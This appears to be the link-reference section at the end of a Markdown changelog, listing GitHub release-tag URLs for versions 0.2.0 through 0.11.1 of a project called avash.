[0.11.1]: https://github.com/AdrienAvalon/avash/releases/tag/v0.11.1
[0.11.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.11.0
[0.10.1]: https://github.com/AdrienAvalon/avash/releases/tag/v0.10.1
[0.10.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.10.0
[0.9.2]: https://github.com/AdrienAvalon/avash/releases/tag/v0.9.2
[0.9.1]: https://github.com/AdrienAvalon/avash/releases/tag/v0.9.1
[0.9.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.9.0
[0.8.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.8.0
[0.2.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.2.0
[0.2.1]: https://github.com/AdrienAvalon/avash/releases/tag/v0.2.1
[0.2.2]: https://github.com/AdrienAvalon/avash/releases/tag/v0.2.2
[0.2.3]: https://github.com/AdrienAvalon/avash/releases/tag/v0.2.3
[0.2.4]: https://github.com/AdrienAvalon/avash/releases/tag/v0.2.4
[0.2.5]: https://github.com/AdrienAvalon/avash/releases/tag/v0.2.5
[0.2.6]: https://github.com/AdrienAvalon/avash/releases/tag/v0.2.6
[0.2.7]: https://github.com/AdrienAvalon/avash/releases/tag/v0.2.7
[0.3.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.3.0
[0.3.1]: https://github.com/AdrienAvalon/avash/releases/tag/v0.3.1
[0.3.2]: https://github.com/AdrienAvalon/avash/releases/tag/v0.3.2
[0.3.3]: https://github.com/AdrienAvalon/avash/releases/tag/v0.3.3
[0.4.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.4.0
[0.4.1]: https://github.com/AdrienAvalon/avash/releases/tag/v0.4.1
[0.4.3]: https://github.com/AdrienAvalon/avash/releases/tag/v0.4.3
[0.5.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.5.0
[0.6.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.6.0
[0.6.1]: https://github.com/AdrienAvalon/avash/releases/tag/v0.6.1
[0.6.2]: https://github.com/AdrienAvalon/avash/releases/tag/v0.6.2
[0.7.0]: https://github.com/AdrienAvalon/avash/releases/tag/v0.7.0
[0.7.1]: https://github.com/AdrienAvalon/avash/releases/tag/v0.7.1
[0.7.2]: https://github.com/AdrienAvalon/avash/releases/tag/v0.7.2
